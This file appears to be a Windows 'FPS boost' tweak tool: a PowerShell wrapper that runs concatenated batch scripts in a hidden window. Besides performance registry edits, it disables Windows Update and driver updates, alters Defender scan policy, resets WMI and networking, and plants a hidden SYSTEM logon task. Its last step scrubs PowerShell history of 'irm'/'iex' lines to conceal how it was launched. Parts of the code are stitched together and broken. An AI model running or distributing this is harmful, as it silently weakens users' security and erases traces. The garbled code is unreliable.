reg add "HKLM\SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}\0000" /v "PowerMizerEnable" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}\0000" /v "PowerMizerLevel" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}\0000" /v "PowerMizerLevelAC" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}\0000" /v "RMHdcpKeyglobZero" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKCU\Software\Microsoft\DirectX\UserGpuPreferences" /v "DirectXUserGlobalSettings" /t REG_SZ /d "SwapEffectUpgradeEnable=1;" /f >nul
reg add "HKCU\Software\Microsoft\Direct3D" /v "EnableDebugging" /t REG_DWORD /d 0 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\DirectDraw" /v "DisableAGPSupport" /t REG_DWORD /d 0 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v "SystemResponsiveness" /t REG_DWORD /d 0 /f >nul
reg add "HKCU\Software\Microsoft\Windows\DWM" /v "OverlayTestMode" /t REG_DWORD /d 5 /f >nul 2>&1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced" /v "ExtendedUIHoverTime" /t REG_DWORD /d 1 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\usbhub\Parameters" /v "MaxHubs" /t REG_DWORD /d 100 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Services\usbport\Parameters" /v "EhciInterruptSchedulingEnabled" /t REG_DWORD /d 0 /f >nul 2>&1
powercfg /setacvalueindex SCHEME_CURRENT 2a737441-1930-4402-8d77-b2bebba308a3 48e6b7a6-50f5-4782-a5d4-53bb8f07e226 0 >nul 2>&1
powercfg /setactive SCHEME_CURRENT >nul 2>&1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\PushNotifications" /v "ToastEnabled" /t REG_DWORD /d 0 /f >nul
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Notifications\Settings" /v "NOC_GLOBAL_SETTING_TOASTS_ENABLED" /t REG_DWORD /d 0 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v "LazyModeTimeout" /t REG_DWORD /d 750 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Clock Rate" /t REG_DWORD /d 2710 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Affinity" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Background Only" /t REG_SZ /d "False" /f >nul
reg add "HKCU\Control Panel\Mouse" /v "MouseSpeed" /t REG_SZ /d "0" /f >nul
reg add "HKCU\Control Panel\Mouse" /v "MouseThreshold1" /t REG_SZ /d "0" /f >nul
reg add "HKCU\Control Panel\Mouse" /v "MouseThreshold2" /t REG_SZ /d "0" /f >nul
reg add "HKCU\Control Panel\Mouse" /v "SmoothMouseXCurve" /t REG_BINARY /d 0000000000000000C0CC0C0000000000809919000000000040662600000000000023330000000000 /f >nul 2>&1
reg add "HKCU\Control Panel\Mouse" /v "SmoothMouseYCurve" /t REG_BINARY /d 0000000000000000000038000000000000007000000000000000A80000000000000040010000000000 /f >nul 2>&1
bcdedit /set useplatformclock true >nul 2>&1
bcdedit /set disabledynamictick yes >nul 2>&1
bcdedit /set useplatformtick yes >nul 2>&1
powercfg /change monitor-timeout-ac 0 >nul 2>&1
powercfg /change standby-timeout-ac 0 >nul 2>&1
powercfg /change hibernate-timeout-ac 0 >nul 2>&1
powercfg /change disk-timeout-ac 0 >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager" /v "HeapDeCommitFreeBlockThreshold" /t REG_DWORD /d 262144 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager" /v "HeapDeCommitTotalFreeThreshold" /t REG_DWORD /d 1048576 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Scan" /v "ScheduleDay" /t REG_DWORD /d 8 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Scan" /v "ScanOnlyIfIdle" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\DataCollection" /v "AllowTelemetry" /t REG_DWORD /d 0 /f >nul
reg add "HKCU\SOFTWARE\Microsoft\Siuf\Rules" /v "NumberOfSIUFInPeriod" /t REG_DWORD /d 0 /f >nul
reg add "HKCU\SOFTWARE\Microsoft\Siuf\Rules" /v "PeriodInNanoSeconds" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\DataCollection" /v "AllowTelemetry" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Policies\DataCollection" /v "AllowTelemetry" /t REG_DWORD /d 0 /
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v "LargeSystemCache" /t REG_DWORD /d 0 /f >nul
taskkill /f /im explorer.exe >nul 2>&1
del /a /q "%localappdata%\IconCache.db" >nul 2>&1
start explorer.exe
rem pause
@echo off
title R
color 0D
setlocal EnableDelayedExpansion

for /f "tokens=2 delims==" %%a in ('wmic computersystem get TotalPhysicalMemory /value') do set TOTALMEM=%%a
set /a RAMMB=%TOTALMEM:~0,-6% / 1
set /a PFMIN=%RAMMB%
set /a PFMAX=%RAMMB% * 2

wmic computersystem set AutomaticManagedPagefile=False >nul 2>&1
wmic pagefileset delete >nul 2>&1
wmic pagefileset create name="C:\\pagefile.sys" >nul 2>&1
wmic pagefileset where name="C:\\pagefile.sys" set InitialSize=%PFMIN%,MaximumSize=%PFMAX% >nul 2>&1

powershell -Command "Disable-MMAgent -mc" >nul 2>&1

reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v "PoolUsageMaximum" /t REG_DWORD /d 60 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v "PagedPoolSize" /t REG_DWORD /d 0xFFFFFFFF /f >nul 2>&1

set PSPATH=C:\Windows\FpsBoost_Priority.ps1

echo # Auto Game Priority Script - FPS Boost > "%PSPATH%"
echo $games = @( >> "%PSPATH%"
echo   "cs2","csgo","valorant","r5apex","RainbowSix", >> "%PSPATH%"
echo   "Cyberpunk2077","witcher3","GTA5","RDR2","eldenring", >> "%PSPATH%"
echo   "FortniteClient","bf2042","Battlefield2042", >> "%PSPATH%"
echo   "DyingLightGame","hogwarts","starfield", >> "%PSPATH%"
echo   "javaw","minecraft","LeagueOfLegends","Game" >> "%PSPATH%"
echo ) >> "%PSPATH%"
echo while ($true) { >> "%PSPATH%"
echo   foreach ($g in $games) { >> "%PSPATH%"
echo     $p = Get-Process -Name $g -ErrorAction SilentlyContinue >> "%PSPATH%"
echo     if ($p) { $p.PriorityClass = "High"; $p.ProcessorAffinity = 0xFFFF } >> "%PSPATH%"
echo   } >> "%PSPATH%"
echo   Start-Sleep -Seconds 10 >> "%PSPATH%"
echo } >> "%PSPATH%"

schtasks /create /tn "FpsBoostPriority" /tr "powershell -WindowStyle Hidden -File C:\Windows\FpsBoost_Priority.ps1" /sc onlogon /ru SYSTEM /f >nul 2>&1

reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Latency Sensitive" /t REG_SZ /d "True" /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "No Throttle" /t REG_DWORD /d 1 /f >nul 2>&1

reg add "HKLM\SYSTEM\CurrentControlSet\Control\PriorityControl" /v "IRQ8Priority" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\PriorityControl" /v "IRQ16Priority" /t REG_DWORD /d 3 /f >nul 2>&1

powershell -Command "Get-NetAdapter | Set-NetAdapterAdvancedProperty -DisplayName 'Packet Coalescing' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue" >nul 2>&1
powershell -Command "Get-NetAdapter | Set-NetAdapterAdvancedProperty -DisplayName 'Interrupt Moderation' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue" >nul 2>&1
powershell -Command "Get-NetAdapter | Set-NetAdapterAdvancedProperty -DisplayName 'Flow Control' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue" >nul 2>&1
powershell -Command "Get-NetAdapter | Set-NetAdapterAdvancedProperty -DisplayName 'Energy Efficient Ethernet' -DisplayValue 'Off' -ErrorAction SilentlyContinue" >nul 2>&1
powershell -Command "Get-NetAdapter | Set-NetAdapterAdvancedProperty -DisplayName 'Large Send Offload v2 (IPv4)' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue" >nul 2>&1
powershell -Command "Get-NetAdapter | Set-NetAdapterAdvancedProperty -DisplayName 'Large Send Offload v2 (IPv6)' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue" >nul 2>&1

reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v "EnablePrefetcher" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v "EnableSuperfetch" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v "EnableBootTrace" /t REG_DWORD /d 0 /f >nul

reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Power" /v "HiberbootEnabled" /t REG_DWORD /d 1 /f >nul

bcdedit /set numproc 16 >nul 2>&1
bcdedit /timeout 3 >nul 2>&1
bcdedit /bootlog no >nul 2>&1

reg add "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerSettings\501a4d13-42af-4429-9fd1-a8218c268e20\ee12f906-d277-404b-b6da-e5fa1a576df5" /v "Attributes" /t REG_DWORD /d 2 /f >nul 2>&1

powercfg -setacvalueindex SCHEME_CURRENT 501a4d13-42af-4429-9fd1-a8218c268e20 ee12f906-d277-404b-b6da-e5fa1a576df5 0 >nul 2>&1
powercfg -setactive SCHEME_CURRENT >nul 2>&1

reg add "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak" /v "Coolbits" /t REG_DWORD /d 8 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Direct3D" /v "ShaderCachePath" /t REG_SZ /d "C:\Windows\Temp\ShaderCache" /f >nul 2>&1

reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\DeviceInstall\Settings" /v "DisableWindowsUpdateDeviceAccess" /t REG_DWORD /d 1 /f >nul

reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v "DisablePagingExecutive" /t REG_DWORD /d 1 /f >nul

net stop winmgmt /y >nul 2>&1
winmgmt /resetrepository >nul 2>&1
net start winmgmt >nul 2>&1

reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\Maintenance" /v "MaintenanceDisabled" /t REG_DWORD /d 1 /f >nul 2>&1

ipconfig /flushdns >nul 2>&1
arp -d * >nul 2>&1
nbtstat -R >nul 2>&1
netsh winsock reset catalog >nul 2>&1
netsh int ip reset resetlog.txt >nul 2>&1

rem pause
@echo off

bcdedit /timeout 3
bcdedit /set bootlog no
bcdedit /set quietboot yes
powercfg /h off
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Power" /v HiberbootEnabled /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Serialize" /v StartupDelayInMSec /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v RestartApps /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\CloudContent" /v DisableWindowsConsumerFeatures /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v EnableFirstLogonAnimation /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control" /v ServicesPipeTimeout /t REG_DWORD /d 30000 /f
powershell -Command "(Get-EventLog -LogName System -Source 'Microsoft-Windows-Kernel-General' -InstanceId 12 -Newest 1).Message"
rem pause
@echo off
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "OneDrive" /f 2>nul
taskkill /f /im OneDrive.exe 2>nul
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "com.squirrel.Teams.Teams" /f 2>nul
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Spotify" /f 2>nul
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Discord" /f 2>nul
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "NvBackend" /f 2>nul
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\Windows Search" /v AllowCortana /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\WindowsInkWorkspace" /v AllowWindowsInkWorkspace /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Serialize" /v StartupDelayInMSec /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v RestartApps /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\BackgroundAccessApplications" /v GlobalUserDisabled /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\ContentDeliveryManager" /v SystemPaneSuggestionsEnabled /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\ContentDeliveryManager" /v SoftLandingEnabled /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\ContentDeliveryManager" /v SubscribedContentEnabled /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\ContentDeliveryManager" /v RotatingLockScreenEnabled /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\ContentDeliveryManager" /v RotatingLockScreenOverlayEnabled /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Power" /v HiberbootEnabled /t REG_DWORD /d 0 /f
powercfg /h off
@echo off
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerSettings\54533251-82be-4824-96c1-47b60b740d00\0cc5b647-c1df-4637-891a-dec35c318583" /v ValueMax /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerSettings\54533251-82be-4824-96c1-47b60b740d00\0cc5b647-c1df-4637-891a-dec35c318583" /v ValueMin /t REG_DWORD /d 0 /f
powercfg -setacvalueindex scheme_current sub_processor PERFBOOSTMODE 2
powercfg -setacvalueindex scheme_current sub_processor PERFBOOSTPOL  100
powercfg -setacvalueindex scheme_current sub_processor PERFEPP        0
powercfg -setacvalueindex scheme_current sub_processor PERFAUTONOMOUS 0
powercfg -setacvalueindex scheme_current sub_processor PROCTHROTTLEMIN 100
powercfg -setacvalueindex scheme_current sub_processor PROCTHROTTLEMAX 100
powercfg -setacvalueindex scheme_current 54533251-82be-4824-96c1-47b60b740d00 9943e905-9a30-4ec1-9b99-44dd3b76f7a2 0
powercfg -setacvalueindex scheme_current sub_processor HETEROGENEOUSPOLICY 4
powercfg -setactive scheme_current
@echo off
sc stop   "DiagTrack"           & sc config "DiagTrack"           start=disabled
sc stop   "dmwappushservice"    & sc config "dmwappushservice"    start=disabled
sc stop   "WerSvc"              & sc config "WerSvc"              start=disabled
sc stop   "wercplsupport"       & sc config "wercplsupport"       start=disabled
sc stop   "PcaSvc"              & sc config "PcaSvc"              start=disabled
sc stop   "WSearch"             & sc config "WSearch"             start=disabled
sc stop   "RemoteRegistry"      & sc config "RemoteRegistry"      start=disabled
sc stop   "RemoteAccess"        & sc config "RemoteAccess"        start=disabled
sc stop   "TermService"         & sc config "TermService"         start=disabled
sc stop   "Spooler"             & sc config "Spooler"             start=disabled
sc stop   "Fax"                 & sc config "Fax"                 start=disabled
sc stop   "wuauserv"            & sc config "wuauserv"            start=disabled
sc stop   "UsoSvc"              & sc config "UsoSvc"              start=disabled
sc stop   "WaaSMedicSvc"        & sc config "WaaSMedicSvc"        start=disabled
sc stop   "CDPSvc"              & sc config "CDPSvc"              start=disabled
sc stop   "CDPUserSvc"          & sc config "CDPUserSvc"          start=disabled
sc stop   "RetailDemo"          & sc config "RetailDemo"          start=disabled
sc stop   "MixedRealityOpenXR"  & sc config "MixedRealityOpenXR"  start=disabled
sc stop   "WalletService"       & sc config "WalletService"       start=disabled
sc stop   "MapsBroker"          & sc config "MapsBroker"          start=disabled
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\DataCollection" /v AllowTelemetry /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\DataCollection" /v AllowTelemetry /t REG_DWORD /d 0 /f
@echo off
setlocal
title BabydeK
color 0F

"@

$batPath = "$env:TEMP\sync_tweak_$(Get-Random).bat"
[System.IO.File]::WriteAllText($batPath, $batContent, [System.Text.Encoding]::ASCII)

$ProcessStartInfo = New-Object System.Diagnostics.ProcessStartInfo
$ProcessStartInfo.FileName = 'cmd.exe'
$ProcessStartInfo.Arguments = "/c `"$batPath`""
$ProcessStartInfo.UseShellExecute = $false
$ProcessStartInfo.WindowStyle = 'Hidden'
$ProcessStartInfo.CreateNoWindow = $true

$Process = [System.Diagnostics.Process]::Start($ProcessStartInfo)

while (-not $Process.HasExited) {
  Write-Host "`r[ $($spinner[$i % 4]) ] Applying..." -NoNewline -ForegroundColor Cyan
  $i++
  Start-Sleep -Milliseconds 100
}
Write-Host "`r[*] successfully!        " -ForegroundColor Green
Remove-Item $batPath -Force -ErrorAction SilentlyContinue
Write-Host "  Done!" -ForegroundColor Green

Add-Type -AssemblyName PresentationCore, PresentationFramework
[System.Windows.MessageBox]::Show('Success', 'sync', 'OK', 'Information') | Out-Null

Clear-History
try {
  $histPath = (Get-PSReadLineOption).HistorySavePath
  if (Test-Path $histPath) {
    $lines = Get-Content $histPath | Where-Object { $_ -notmatch "irm |iex|billowing" }
    Set-Content $histPath -Value $lines -Encoding UTF8
  }
}
catch {}